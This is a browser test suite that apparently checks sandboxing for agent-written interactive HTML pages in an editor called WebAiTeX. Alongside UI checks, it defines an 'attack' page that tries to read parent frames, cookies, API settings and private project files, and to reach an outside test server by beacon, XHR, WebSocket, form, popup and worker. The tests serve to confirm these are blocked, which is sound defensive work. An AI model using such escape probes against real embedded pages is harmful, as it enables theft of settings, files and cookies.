// Interactive pages (update46 item 1): the pages an agent writes to
// .webaitex-local/explain/ run their scripts beside the chat, other HTML files
// after Run, and neither gets out: from the reply's link to what the page
// does, in the tab, in a tab of its own, on a phone and in a folder without Git.
import './fixtures/pageaddress.mjs';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { after, afterEach, before, describe, test } from 'node:test';
import { startWorkbench, skip, paperSkip, q, sleep } from './fixtures/workbench.mjs';
import { hasScripts, isExplainPage, isPrivatePath, titleOf } from '../shared/explain.js';

const MAIN = `\\documentclass{article}
\\begin{document}
First page.
${Array.from({ length: 30 }, (_, i) => `Line ${i} of the proof.`).join('\n\n')}
\\newpage
Second page.
\\end{document}
`;
const DIR = '.webaitex-local/explain';
/** A page with a slider, buttons and formulas, and links to the paper. */
const ellipsoid = (word = 'Ellipsoid') => `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>${word} &amp; its axes</title>
<style>body { font: 16px sans-serif; margin: 20px } .tall { height: 1500px }</style></head><body>
<h1 id="top">${word}</h1>
<input id="a" type="range" min="1" max="9" value="3"><output id="out"></output>
<button id="more">More</button> <span id="n">0</span>
<p id="f"></p>
<p><a id="tex" href="main.tex:20">the estimate</a> <a id="pdf" href="main.pdf#page=2">its page</a> <a id="gone" href="nothing.tex">gone</a> <a id="out1" href="https://example.com/x">elsewhere</a> <a id="jump" href="#end">end</a></p>
<div class="tall"></div><p id="end">The end</p>
<script>
const a = document.getElementById('a'), out = document.getElementById('out'), n = document.getElementById('n');
localStorage.setItem('seen', Number(localStorage.getItem('seen') || 0) + 1);
const show = () => { out.textContent = 'a = ' + a.value; katex.render('\\\\int_0^{' + a.value + '} \\\\mathbb{E}\\\\,dx', document.getElementById('f')); };
a.addEventListener('input', show); show();
document.getElementById('more').onclick = () => { n.textContent = Number(n.textContent) + 1; };
</script></body></html>`;
// What a page may try, and what comes of it: window.tried = { name: 'no' | what it got }.
const attack = (outside) => `<!DOCTYPE html><title>Attack</title><body><p id="state">trying</p><script>
window.tried = {};
const t = async (name, fn) => { try { const v = await Promise.race([fn(), new Promise((r) => setTimeout(() => r('no answer'), 2000))]); tried[name] = v === undefined ? 'no' : String(v).slice(0, 200); } catch (e) { tried[name] = 'no'; } };
const load = (tag, attr, url) => new Promise((r) => { const e = document.createElement(tag); e[attr] = url; if (tag === 'link') e.rel = 'stylesheet'; e.onload = () => r('loaded ' + url); e.onerror = () => r(undefined); document.body.append(e); });
const here = location.origin === 'null' ? new URL(document.baseURI).origin : location.origin;
Promise.all([
  t('workbench', () => parent.parent.document.title),
  t('frame', () => parent.document.title),
  t('top', () => top.document.title),
  t('opener', () => opener.document.title),
  t('cookie', () => document.cookie || undefined),
  t('api', () => fetch(here + '/api/settings').then((r) => r.text())),
  t('apiNoCors', () => fetch(here + '/api/settings', { mode: 'no-cors' }).then((r) => 'sent ' + r.type)),
  t('apiScript', () => load('script', 'src', here + '/api/settings')),
  t('file', () => fetch('../../main.tex').then((r) => r.text())),
  t('fileScript', () => load('script', 'src', here + '/api/raw?path=main.tex')),
  t('local', () => fetch('../secret.json').then((r) => r.text())),
  t('localImage', () => load('img', 'src', '../secret.png')),
  t('image', () => load('img', 'src', ${q(outside)} + '/pic.png')),
  t('style', () => load('link', 'href', ${q(outside)} + '/s.css')),
  t('beacon', () => navigator.sendBeacon(${q(outside)} + '/beacon', 'x') ? undefined : undefined),
  t('xhr', () => new Promise((r) => { const x = new XMLHttpRequest(); x.onload = () => r(x.responseText); x.onerror = () => r(undefined); x.open('GET', ${q(outside)} + '/xhr'); x.send(); })),
  t('socket', () => new Promise((r) => { const s = new WebSocket(${q(outside.replace('http', 'ws'))} + '/ws'); s.onopen = () => r('open'); s.onerror = () => r(undefined); })),
  t('form', () => { const f = document.createElement('form'); f.action = ${q(outside)} + '/form'; f.method = 'post'; document.body.append(f); f.submit(); }),
  t('popup', () => { const w = window.open(${q(outside)} + '/popup'); return w ? 'opened' : undefined; }),
  t('rtc', () => typeof RTCPeerConnection === 'undefined' ? undefined : 'there'),
  t('ownFrame', () => { const f = document.createElement('iframe'); f.srcdoc = '<p>x'; document.body.append(f); return f.contentWindow && f.contentWindow.RTCPeerConnection ? 'there' : undefined; }),
  t('worker', () => { const w = new Worker(URL.createObjectURL(new Blob(['fetch(' + ${q(q(outside))} + ' + "/worker")']))); return undefined; }),
  t('link', () => { const a = document.createElement('a'); a.href = 'main.tex:5'; document.body.append(a); a.click(); }),
  t('fakeMessage', () => { parent.parent.postMessage({ webaitexPage: { link: 'main.tex:5' } }, '*'); parent.postMessage({ webaitexPage: { link: 'main.tex:5' } }, '*'); }),
]).then(() => { document.getElementById('state').textContent = 'done'; });
window.leave = () => { location.href = ${q(outside)} + '/left'; };
window.leaveTop = () => { try { top.location.href = ${q(outside)} + '/top'; } catch { /* not allowed */ } };
</script>`;

test('which files are pages, which are private, and what an HTML file has', () => {
  for (const p of [`${DIR}/a.html`, `${DIR}/b/c.HTM`, `./${DIR}/a.html`]) { assert.equal(isExplainPage(p), true, p); assert.equal(isPrivatePath(p), false, p); }
  for (const p of ['explain/a.html', `${DIR}/a.js`, `${DIR}/../workspace.json`, `${DIR}/../x.html`, '.webaitex-local/a.html', `sub/${DIR}/a.html`]) assert.equal(isExplainPage(p), false, p);
  for (const p of ['.webaitex-local', '.webaitex-local/workspace.json', '.Webaitex-Local/x.html', `sub/${DIR}/a.html`, `${DIR}/data.json`]) assert.equal(isPrivatePath(p), true, p);
  assert.equal(isPrivatePath('notes/webaitex-local.md'), false);
  for (const h of ['<script>1</script>', '<SCRIPT src="a.js"></SCRIPT>', '<script type="module">1</script>', '<button onclick="go()">', "<a href='javascript:go()'>x</a>", '<body onload=go()>']) assert.equal(hasScripts(h), true, h);
  for (const h of ['<p>script</p>', '<!-- <script>1</script> -->', '<script type="application/ld+json">{}</script>', '<p title=" onclick=x ">a</p>', '<style>a[onclick=x]{}</style>', '']) assert.equal(hasScripts(h), false, h);
  assert.equal(titleOf('<head><title>A &amp; B\n &#8212; c</title>'), 'A & B — c');
  assert.equal(titleOf('<p>none'), '');
});

describe('a page beside the chat', { skip }, () => {
  let wb; let net; let outside; const reached = [];
  const write = (name, text) => wb.write(`${DIR}/${name}`, text);
  before(async () => {
    net = http.createServer((req, res) => { reached.push(req.url); res.setHeader('Access-Control-Allow-Origin', '*'); res.end('outside'); });
    net.on('upgrade', (req, s) => { reached.push(req.url); s.destroy(); });
    await new Promise((r) => net.listen(0, '127.0.0.1', r));
    outside = `http://localhost:${net.address().port}`;
    wb = await startWorkbench({ files: { 'main.tex': MAIN, 'notes.md': '# Notes\n\nText.\n', 'pic.png': Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64') } });
  });
  after(async () => { await wb?.close(); net?.close(); });
  afterEach(async () => { await wb.reset(); });

  const src = (page) => page.waitFor(`document.querySelector('.page-frame:not(.away) iframe')?.src`);
  /** The page itself, inside the frame shown. */
  const inside = async (page, n = null) => page.frame(`${new URL(await src(page)).pathname.replace(/frame$/, 'p/')}`);
  const at = async (page, f, sel) => {
    const o = await page.eval(`(() => { const r = document.querySelector('.page-frame:not(.away) iframe').getBoundingClientRect(); return [r.left, r.top]; })()`);
    const r = await f.eval(`(() => { const e = document.querySelector(${q(sel)}); e.scrollIntoView({ block: 'nearest' }); const r = e.getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; })()`);
    return [o[0] + r[0], o[1] + r[1]];
  };
  const press = async (page, f, sel) => { await page.clickAt(...await at(page, f, sel)); };
  const shown = (page) => page.eval(`document.querySelector('[role=tab][data-tab-id][aria-selected=true]')?.textContent`);
  const views = (page) => page.eval(`[...document.querySelectorAll('.html-tab .toolbar .seg [data-view]')].map((b) => b.dataset.view).join(' ')`);

  test('Claude writes a page and links it: it runs in a tab, with its formulas, and its links lead to the paper', { skip: paperSkip, timeout: 120000 }, async () => {
    await wb.build('main.tex');
    const page = await wb.open('notes.md');
    wb.script({ blocks: [{ type: 'edit', files: { [`${DIR}/ellipsoid.html`]: ellipsoid() } }, { type: 'text', text: `See [the picture](<${DIR}/ellipsoid.html>).` }] });
    await wb.ask(page, 'explain it');
    await wb.idle(page);
    assert.equal(await page.eval(`document.querySelectorAll('.page-frame').length`), 0, 'nothing opens by itself');
    // The card: what the page is called, and its file.
    await page.hover('.msg a.file-ref');
    await page.waitFor(`document.querySelector('.file-ref-preview .frp-page')?.textContent === 'Ellipsoid & its axes'`);
    assert.equal(await page.eval(`document.querySelector('.file-ref-preview .frp-head').textContent`), 'ellipsoid.html');
    await page.click('.msg a.file-ref');
    const f = await inside(page);
    await f.waitFor(`document.querySelector('#f .katex')`);
    assert.equal(await views(page), 'source preview');
    assert.equal(await page.eval(`document.querySelectorAll('.html-tab .toolbar [data-action=find], .html-tab .toolbar [data-tool], .html-tab .toolbar .zoom-group, .html-tab .run-page').length`), 0, 'nothing that looks into the page');
    // Everything works: the button, the slider, the storage, the fonts.
    await press(page, f, '#more'); await press(page, f, '#more');
    await f.waitFor(`document.getElementById('n').textContent === '2'`);
    await press(page, f, '#a');
    await page.key('ArrowRight', 'ArrowRight', 39);
    await f.waitFor(`document.getElementById('out').textContent === 'a = 6' && document.querySelector('#f').textContent.includes('6')`);
    assert.equal(await f.eval(`document.fonts.ready.then(() => [...document.fonts].filter((x) => x.status === 'loaded').map((x) => x.family).includes('KaTeX_AMS'))`), true, 'KaTeX has its fonts');
    assert.equal(await f.eval(`localStorage.getItem('seen')`), '1');
    // A link within the page stays there.
    await press(page, f, '#jump');
    await f.waitFor('scrollY > 500');
    // To a line of the source: the paper opens there, and the page stays in its tab as it was.
    await press(page, f, '#tex');
    await page.waitFor(`document.querySelector('[role=tab][data-tab-id][aria-selected=true]')?.textContent.includes('main.tex')`);
    await page.waitFor(`(() => { const t = [...document.querySelectorAll('.tex-pane .cm-line')].some((l) => l.textContent.includes('of the proof')); const s = document.querySelector('.pdf-pane'); return t || !!s; })()`);
    assert.equal(await page.eval(`document.querySelectorAll('[role=tab][data-tab-id]').length`), 3);
    await wb.tab(page, 'ellipsoid.html');
    await page.waitFor(`document.querySelector('.page-frame:not(.away) iframe')`);
    assert.equal(await f.eval(`document.getElementById('n').textContent`), '2', 'not started anew');
    // To a page of its PDF: the paper, at that page.
    await press(page, f, '#pdf');
    await page.waitFor(`document.querySelector('[role=tab][data-tab-id][aria-selected=true]')?.textContent.includes('main.tex')`);
    await page.waitFor(`document.querySelector('.page-input')?.value === '2'`);
    await wb.tab(page, 'ellipsoid.html');
    await press(page, f, '#gone');
    await page.waitFor(`document.body.textContent.includes('nothing.tex does not exist')`);
    // Another site: the address first, then a click of its own.
    await press(page, f, '#out1');
    const around = await page.frame(new URL(await src(page)).pathname);
    await around.waitFor(`document.querySelector('.bar.leave')?.textContent.includes('https://example.com/x')`);
    await around.eval(`document.querySelector('[data-action=close-bar]').click()`);
    // The agent changes the page: the tab shows the new version, where it was read.
    await f.eval('scrollTo(0, 300)');
    await sleep(600);
    write('ellipsoid.html', ellipsoid('Sphere'));
    const f2 = await page.frame(`${new URL(await src(page)).pathname.replace(/frame$/, 'p/')}${DIR}/ellipsoid.html?v=1`);
    await f2.waitFor(`document.querySelector('h1').textContent === 'Sphere' && scrollY === 300`);
    // After a reload, its tab runs again; what it stored is gone.
    await sleep(700);
    await page.reload();
    const f3 = await inside(page);
    await f3.waitFor(`document.querySelector('#f .katex') && localStorage.getItem('seen') === '1'`);
    assert.deepEqual(page.errors, []);
  });

  test('Open in browser: the same page in a tab of its own; its links open WebAiTeX in a new one, at the place', { timeout: 120000 }, async () => {
    write('own.html', ellipsoid('Own'));
    const page = await wb.open(`${DIR}/own.html`);
    const here = new URL(await src(page)).pathname.split('/')[2];
    await menu(page, 'open-html');
    const f = await page.frame(new URL((await page.frame(`/p/${DIR}/own.html`, { not: here })).url).pathname); // (this one: the tabs its links open may run it too)
    await f.waitFor(`document.querySelector('#f .katex') && document.fonts.check('16px KaTeX_Main')`);
    const own = await wb.browser.tabAt(new URL(f.url).pathname.replace(/p\/.*$/, 'frame'));
    const click = async (sel) => { const [x, y] = await f.eval(`(() => { const r = document.querySelector(${q(sel)}).getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; })()`); await own.clickAt(x, y); };
    await click('#more');
    await f.waitFor(`document.getElementById('n').textContent === '1'`);
    await click('#tex');
    const at = await wb.browser.tabAt('main.tex');
    await at.waitFor(`document.querySelector('[role=tab][data-tab-id][aria-selected=true]')?.textContent.includes('main.tex')`);
    await at.waitFor(`document.querySelector('.cm-activeLineGutter')?.textContent === '20'`);
    assert.equal(await f.eval(`document.getElementById('n').textContent`), '1', 'the page stays as it is');
    await click('#pdf');
    const pdf = await wb.browser.tabAt('main.pdf');
    await pdf.waitFor(`document.querySelector('.page-input')?.value === '2'`);
    // (A file that is not there, or is not for opening: a line of text, nothing more.)
    await click('#gone');
    const gone = await wb.browser.tabAt('to=nothing.tex');
    await gone.waitFor(`document.body.textContent.includes('not in the project')`);
    for (const p of [own, at, pdf, gone]) await p.close();
  });

  /** What a page that tried everything got, and that nothing of it arrived outside. */
  const gotNothing = async (f, where) => {
    await f.waitFor(`document.getElementById('state')?.textContent === 'done'`).catch(async (e) => { throw new Error(`${where}: ${JSON.stringify(await f.eval('[document.readyState, window.tried, document.body && document.body.innerHTML.slice(0, 300)]').catch((x) => x.message))}`, { cause: e }); });
    const tried = await f.eval('window.tried');
    assert.deepEqual(Object.entries(tried).filter(([, v]) => !['no', 'no answer'].includes(v)), [], where);
    assert.ok(Object.keys(tried).length > 22, JSON.stringify(tried));
    // Nor does it get away: not with its frame, not with the window.
    await f.eval('void setTimeout(() => { leaveTop(); leave(); }, 50)');
    await sleep(500);
    assert.deepEqual(reached, [], where);
  };
  const menu = async (page, action) => { await page.click('.html-tab .toolbar .menu-toggle'); await page.click(`.menu [data-action=${action}]`); };

  test('a page is shut in, in its tab and with Open in browser, and so is any HTML file that is run', { timeout: 120000 }, async () => {
    wb.write('.webaitex-local/secret.json', '{"secret":1}');
    fs.copyFileSync(path.join(wb.repo, 'pic.png'), path.join(wb.repo, '.webaitex-local/secret.png'));
    write('attack.html', attack(outside));
    wb.write('attack.html', attack(outside));
    reached.length = 0;
    const page = await wb.open(`${DIR}/attack.html`);
    const f = await inside(page);
    await gotNothing(f, 'in its tab');
    assert.equal(await page.eval(`document.querySelectorAll('[role=tab][data-tab-id]').length`), 1, 'nothing opened without a click');
    // (One line says what was blocked.)
    const around = await page.frame(new URL(await src(page)).pathname);
    assert.match(await around.eval(`document.querySelector('.bar.blocked').textContent`), /internet was blocked/);
    // In a tab of its own; no share link is offered, and the server refuses one.
    const first = new URL(await src(page)).pathname;
    await page.click('.html-tab .toolbar .menu-toggle');
    await page.waitFor(`document.querySelector('.menu [data-action=open-html]')`);
    assert.equal(await page.eval(`!!document.querySelector('.menu [data-action=share-file]')`), false);
    assert.equal(await page.eval(`document.querySelector('.menu [data-action=print]').disabled`), true);
    await page.click('.menu [data-action=open-html]');
    const own = await page.frame(`/p/${DIR}/attack.html`, { not: first.split('/')[2] });
    await gotNothing(own, 'in a browser tab');
    await (await wb.browser.tabAt('/x/')).close();
    // Another HTML file with the same script, after Run.
    await wb.file(page, 'attack.html');
    await page.click('.html-tab [data-view=preview]');
    await page.click('.html-tab [data-action=run-page]');
    await gotNothing(await inside(page), 'another HTML file');
  });

  test('what is not a page stays private: no link, address or request opens it, and a page\'s token opens that page only', { timeout: 120000 }, async () => {
    write('a.html', ellipsoid());
    write('data.json', '{}');
    wb.write('.webaitex-local/secret.json', '{"secret":1}');
    const status = async (url, opts) => (await fetch(`${wb.base}${url}`, opts)).status;
    const post = (url, body) => status(url, { method: 'POST', headers: { 'Content-Type': 'application/json', Origin: wb.base }, body: JSON.stringify(body) });
    const enc = encodeURIComponent;
    for (const p of ['.webaitex-local/secret.json', '.webaitex-local/workspace.json', `${DIR}/data.json`, `${DIR}/../secret.json`, '.Webaitex-local/secret.json']) {
      for (const url of ['/api/repo/file', '/api/raw']) assert.ok([400, 404].includes(await status(`${url}?repo=${enc(wb.repo)}&path=${enc(p)}`)), `${url} ${p}`);
      assert.equal((await wb.post('/api/repo/exists', { repo: wb.repo, paths: [p] })).exists[p], false, p);
      assert.ok([400, 404].includes(await post('/api/page/token', { repo: wb.repo, path: p })), p);
    }
    assert.equal(await post('/api/shares', { repo: wb.repo, path: `${DIR}/a.html` }), 403, 'local mode shares nothing at all');
    const r = await wb.post('/api/page/token', { repo: wb.repo, path: `${DIR}/a.html` });
    const base = r.frame.replace(/frame$/, '');
    assert.equal(await status(r.frame), 200);
    assert.equal(await status(`${base}p/${DIR}/a.html`), 200);
    for (const p of [`${DIR}/data.json`, 'pic.png', 'main.tex', '.webaitex-local/secret.json', `${DIR}/../secret.json`]) assert.equal(await status(`${base}p/${p}`), 404, p);
    assert.equal(await status(`/r/${base.split('/')[2]}/main.tex`), 401, 'not a token for /r/');
    const own = (await wb.post('/api/html/token', { repo: wb.repo })).base.split('/')[2];
    assert.equal(await status(`/x/${own}/frame`), 401, 'nor the other way round');
    assert.equal(await status(`/x/${base.split('/')[2].slice(0, -2)}xx/frame`), 401);
    // Links to it: the folder is not in the tree, and a deep link to what is private says that it is not there.
    const page = await wb.open('.webaitex-local/secret.json'.replace(/.*/, 'notes.md'));
    await page.goto(wb.url('.webaitex-local/secret.json'));
    await page.waitFor(`document.querySelector('.missing-file')`);
    await page.click('[data-activity=files]');
    await page.waitFor(`document.querySelector('.panel-body.tree .tree-row[data-path="main.tex"]')`);
    assert.equal(await page.eval(`document.querySelectorAll('.tree-row[data-path^=".webaitex-local"]').length`), 0);
  });

  test('a page in an endless loop does not lock WebAiTeX: it says so, and after opening it again the page waits for Run', { timeout: 120000 }, async () => {
    write('loop.html', `<!DOCTYPE html><title>Loop</title><p>before</p><script>for (;;);</script>`);
    write('fine.html', ellipsoid('Fine'));
    // Another page is open already: it goes on (each has a process of its own).
    const page = await wb.open(`${DIR}/fine.html`);
    const fine = await inside(page);
    await fine.waitFor(`document.querySelector('#f .katex')`);
    await page.eval(`location.href = ${q(wb.url(`${DIR}/loop.html`))}`);
    await page.waitFor(`document.querySelector('.page-frame:not(.away) .page-stuck')`, 15000);
    await sleep(1500);
    assert.equal(await page.eval(`document.querySelectorAll('.page-frame .page-stuck').length`), 1);
    await wb.tab(page, 'fine.html');
    await press(page, fine, '#more');
    await fine.waitFor(`document.getElementById('n').textContent === '1'`);
    // The workbench answers meanwhile.
    await wb.file(page, 'notes.md');
    await wb.tab(page, 'loop.html');
    await sleep(700);
    await page.close();
    const again = await wb.open();
    const ask = `document.querySelector('.page-ask [data-action=run-page]')`;
    await again.waitFor(ask);
    assert.equal(await again.eval(`document.querySelectorAll('.page-frame').length`), 0);
    await wb.file(again, 'notes.md');
    await wb.tab(again, 'loop.html');
    // Run starts it; Stop, when it hangs again, ends it.
    await again.click('.page-ask [data-action=run-page]');
    await again.click('.page-stuck [data-action=stop-page]');
    await again.waitFor(`${ask} && !document.querySelector('.page-frame')`);
    // The agent repaired it: Run, and the next time it starts by itself.
    write('loop.html', ellipsoid('Repaired'));
    await again.click('.page-ask [data-action=run-page]');
    await (await inside(again)).waitFor(`document.querySelector('#f .katex')`);
    await again.reload();
    await (await inside(again)).waitFor(`document.querySelector('h1').textContent === 'Repaired'`);
  });

  test('other HTML files are static until Run; Stop leads back to the same place, with the notes; a reload starts static', { timeout: 120000 }, async () => {
    const lines = Array.from({ length: 80 }, (_, i) => `<p id="p${i}">Paragraph ${i} of the page.</p>`).join('\n');
    wb.write('js/part.js', 'document.getElementById("state").textContent += " own script"; fetch("../notes.md").then((r) => r.text()).then((x) => { window.read = x; }, () => { window.read = null; });');
    wb.write('plain.html', `<!DOCTYPE html><title>Plain</title><h1>Plain</h1>\n${lines}`);
    wb.write('live.html', `<!DOCTYPE html><title>Live</title><p id="state">static</p><p id="f"></p><img id="pic" src="pic.png"><script>document.getElementById('state').textContent = 'running'; katex.render('x^2', document.getElementById('f'));</script><script src="js/part.js"></script><script src="${outside}/lib.js"></script>\n${lines}`);
    const page = await wb.open('plain.html');
    await page.waitFor(`document.querySelector('.html-frame')?.contentDocument?.querySelector('#p79')`);
    assert.equal(await page.eval(`document.querySelectorAll('.run-page').length`), 0, 'no scripts, no Run');
    await wb.file(page, 'live.html');
    await page.click('.html-tab [data-view=preview]');
    const doc = `document.querySelector('.html-frame')?.contentDocument`;
    await page.waitFor(`${doc}?.querySelector('#p79')`);
    assert.equal(await page.eval(`${doc}.getElementById('state').textContent`), 'static');
    assert.equal(await page.eval(`document.querySelectorAll('.html-tab .toolbar [data-tool=rect], .html-tab .toolbar [data-action=find], .html-tab .toolbar .zoom-group').length`), 3);
    assert.equal(await views(page), 'source preview split');
    // A Note, and a place to come back to.
    await page.eval(`document.querySelector('.html-scroll').scrollTop = 900`);
    await sleep(500);
    await page.click('.html-tab .toolbar [data-tool=rect]');
    const r = await page.eval(`(() => { const r = document.querySelector('.html-scroll').getBoundingClientRect(); return [r.left + 80, r.top + 120]; })()`);
    await page.drag(r[0], r[1], r[0] + 260, r[1] + 90);
    await page.waitFor(`document.querySelector('.md-marker')`);
    await page.key('Escape', 'Escape', 27);
    const top = await page.eval(`document.querySelector('.html-scroll').scrollTop`);
    reached.length = 0; // (the static preview asked for the script it doesn't run, as before)
    await page.click('.html-tab [data-action=run-page]');
    const f = await inside(page);
    await f.waitFor(`document.getElementById('state').textContent === 'running own script' && document.querySelector('#f .katex') && document.getElementById('pic').naturalWidth === 1`);
    await f.waitFor(`window.read === null`); // (the files it refers to are loaded; their contents it can't read)
    await (await page.frame(new URL(await src(page)).pathname)).waitFor(`document.querySelector('.bar.blocked')`);
    assert.deepEqual(reached, []);
    assert.equal(await views(page), 'source preview');
    assert.equal(await page.eval(`document.querySelectorAll('.html-tab .toolbar [data-tool], .html-tab .toolbar [data-action=find], .html-tab .toolbar .zoom-group').length`), 0);
    await page.click('.html-tab [data-action=stop-page]');
    await page.waitFor(`${doc}?.querySelector('#p79') && document.querySelector('.md-marker')`);
    await page.waitFor(`Math.abs(document.querySelector('.html-scroll').scrollTop - ${top}) < 30`);
    assert.equal(await views(page), 'source preview split');
    // From Split, Stop leads back to Split.
    await page.click('.html-tab [data-view=split]');
    await page.click('.html-tab [data-action=run-page]');
    await inside(page);
    assert.equal(await page.eval(`document.querySelectorAll('.html-source').length`), 0);
    await page.click('.html-tab [data-action=stop-page]');
    await page.waitFor(`document.querySelector('.html-source') && ${doc}?.querySelector('#p79')`);
    await page.click('.html-tab [data-view=preview]');
    await page.click('.html-tab [data-action=run-page]');
    await inside(page);
    await sleep(700);
    await page.reload();
    await page.waitFor(`${doc}?.getElementById('state')?.textContent === 'static' && document.querySelector('[data-action=run-page]')`);
    assert.equal(await page.eval(`document.querySelectorAll('.page-frame').length`), 0);
    assert.deepEqual(page.errors, []);
  });

  test('on a phone: a link in a reply opens the page over the chat, and Back leads to the chat again', { timeout: 120000 }, async () => {
    write('phone.html', ellipsoid('Phone'));
    wb.write('live.html', `<!DOCTYPE html><title>Live</title><p id="state">static</p><script>document.getElementById('state').textContent = 'running';</script>`);
    const P = '.agent-panel[data-agent=claude]';
    const page = await wb.open('notes.md', { phone: true });
    await page.eval(`document.querySelector('[data-action=open-agent]').click()`);
    if (!(await page.eval(`!!document.querySelector('${P}')`))) await page.click('.m-panes [data-pane=claude]');
    await page.waitFor(`document.querySelector('${P} textarea.general-input')`);
    wb.script({ blocks: [{ type: 'text', text: `See [the picture](<${DIR}/phone.html>).` }] });
    await page.eval(`document.querySelector('${P} textarea.general-input').focus()`);
    await page.type('go');
    await page.click(`${P} [data-action=send]`);
    await page.waitFor(`document.querySelector('${P} .msg.assistant a.file-ref')`);
    await wb.idle(page);
    await page.eval(`document.activeElement.blur()`);
    await page.click(`${P} .msg.assistant a.file-ref`);
    const f = await inside(page);
    await f.waitFor(`document.querySelector('#f .katex')`);
    await page.waitFor(`!document.querySelector('.m-drawer')`);
    assert.equal(await page.eval(`document.querySelectorAll('.m-toolbar .m-rect, .m-toolbar .run-page').length`), 0);
    const box = await page.eval(`(() => { const a = document.querySelector('.page-frame').getBoundingClientRect(), b = document.querySelector('.m-doc').getBoundingClientRect(); return [a.left - b.left, a.top - b.top, a.width - b.width, a.height - b.height]; })()`);
    assert.deepEqual(box, [0, 0, 0, 0], 'the page has the whole screen below the bar');
    const [x, y] = await at(page, f, '#more');
    await page.tap(x, y);
    await f.waitFor(`document.getElementById('n').textContent === '1'`);
    await page.eval('history.back()');
    await page.waitFor(`document.querySelector('.m-drawer ${P}')`);
    // Another HTML file has its Run button in the bar.
    await page.goto(wb.url('live.html'));
    await page.click('.m-toolbar [data-action=run-page]');
    await (await inside(page)).waitFor(`document.getElementById('state').textContent === 'running'`);
    assert.equal(await page.eval(`document.querySelectorAll('.m-toolbar .m-rect').length`), 0);
    await page.click('.m-toolbar [data-action=stop-page]');
    await page.waitFor(`document.querySelector('.html-frame') && document.querySelector('.m-toolbar .m-rect')`);
    assert.deepEqual(page.errors, []);
  });

  test('a page that brings its own KaTeX works too, and the links of one copied into the repository', { timeout: 120000 }, async () => {
    wb.write('copied/e.html', ellipsoid('Copied').replace('href="main.tex:20"', 'href="../notes.md:3"').replace('href="main.pdf#page=2"', 'href="notes.md#notes"'));
    write('own.html', ellipsoid('Own').replace('<style>', '<script>window.katex = { render: (x, el) => { el.innerHTML = "<b class=katex>own</b>"; } };</script><style>'));
    const page = await wb.open(`${DIR}/own.html`);
    await (await inside(page)).waitFor(`document.querySelector('#f b.katex')?.textContent === 'own'`);
    await page.goto(wb.url('copied/e.html'));
    await page.click('.html-tab [data-view=preview]');
    await page.click('.html-tab [data-action=run-page]');
    const f = await inside(page);
    await f.waitFor(`document.querySelector('#f .katex')`);
    await press(page, f, '#pdf'); // from the root
    await page.waitFor(`document.querySelector('[role=tab][data-tab-id][aria-selected=true]')?.textContent.includes('notes.md')`);
    await wb.tab(page, 'e.html');
    await press(page, f, '#tex'); // beside the page
    await page.waitFor(`document.querySelector('[role=tab][data-tab-id][aria-selected=true]')?.textContent.includes('notes.md')`);
  });

  test('in a folder without Git that Syncthing syncs: the page opens, and its folder is neither shown nor synced', { timeout: 120000 }, async () => {
    const dir = path.join(wb.tmp, 'synced');
    fs.mkdirSync(path.join(dir, '.stfolder'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'a.txt'), 'x');
    const page = await wb.browser.newPage(wb.base);
    wb.pages.push(page);
    await page.waitFor(`document.querySelector('[data-path=${q(dir)}]')`);
    await page.eval(`document.querySelector('.hb-row[data-path=${q(dir)}]').dispatchEvent(new MouseEvent('dblclick', { bubbles: true }))`);
    await page.waitFor(`document.querySelector('.hb-row[data-path=${q(path.join(dir, 'a.txt'))}]')`);
    await page.click('[data-activity=claude]');
    await page.waitFor(`document.querySelector('.agent-panel[data-agent=claude] textarea.general-input')`);
    wb.script({ blocks: [{ type: 'edit', files: { [`${DIR}/f.html`]: ellipsoid('Folder') } }, { type: 'text', text: `See [the picture](<${DIR}/f.html>) and [a](a.txt).` }] });
    await wb.ask(page, 'explain');
    await wb.idle(page);
    await wb.until(() => fs.existsSync(path.join(dir, '.stignore')), 5000, '.stignore');
    assert.match(fs.readFileSync(path.join(dir, '.stignore'), 'utf8'), /\.webaitex-local/);
    assert.equal(await page.eval(`[...document.querySelectorAll('[data-path]')].some((e) => e.dataset.path.includes('.webaitex-local'))`), false);
    await page.click('.msg a.file-ref');
    const f = await inside(page);
    await f.waitFor(`document.querySelector('#f .katex')`);
    fs.writeFileSync(path.join(dir, DIR, 'f.html'), ellipsoid('Folder again'));
    await (await page.frame('?v=1')).waitFor(`document.querySelector('h1').textContent === 'Folder again'`);
    await page.click('.html-tab [data-view=source]');
    await page.waitFor(`document.querySelector('.html-source .cm-content')?.textContent.includes('Folder again')`);
    await page.click('.tab-close');
    await page.waitFor(`document.querySelector('[data-path=${q(path.join(dir, 'a.txt'))}]')`);
    assert.deepEqual(page.errors, []);
  });
});
